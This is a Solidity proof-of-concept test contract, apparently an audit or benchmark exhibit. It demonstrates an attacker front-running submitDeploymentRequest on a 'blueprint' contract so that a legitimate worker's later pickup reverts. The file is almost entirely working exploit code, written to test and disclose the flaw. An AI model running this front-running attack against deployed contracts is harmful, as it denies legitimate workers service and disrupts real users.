// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_446_L09_r1 is ExhibitHarness {
    address internal victim = address(0xBEEF01);
    address internal attacker = address(0xA77AC4);
    address internal worker = address(0xCAFE02);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _victim(victim);
        _attacker(attacker);

        // Request A: legitimate worker pickup succeeds before attack
        (bytes32 pidA, bytes32 reqA) = _createMinimalRequest(bytes32(uint256(0xA1)));
        bytes memory dataA = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pidA, reqA
        );
        vm.prank(worker);
        bool okBefore = _probe("workerPickup", address(blueprint), dataA);
        assertTrue(okBefore, "legit pickup before attack failed");

        // Request B: attacker front-runs pickup of a fresh minimal request
        (bytes32 pidB, bytes32 reqB) = _createMinimalRequest(bytes32(uint256(0xB2)));
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pidB, reqB);

        // Fresh legitimate pickup of request B must now revert
        bytes memory dataB = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pidB, reqB
        );
        vm.prank(worker);
        bool okAfter = _probe("workerPickup", address(blueprint), dataB);
        assertFalse(okAfter, "worker still able to pick up after attacker");
    }

    function _createMinimalRequest(bytes32 pid) internal returns (bytes32, bytes32) {
        vm.prank(victim);
        bytes32 req = blueprint.createProjectIDAndDeploymentRequest(pid, "a", "b");
        return (pid, req);
    }
}
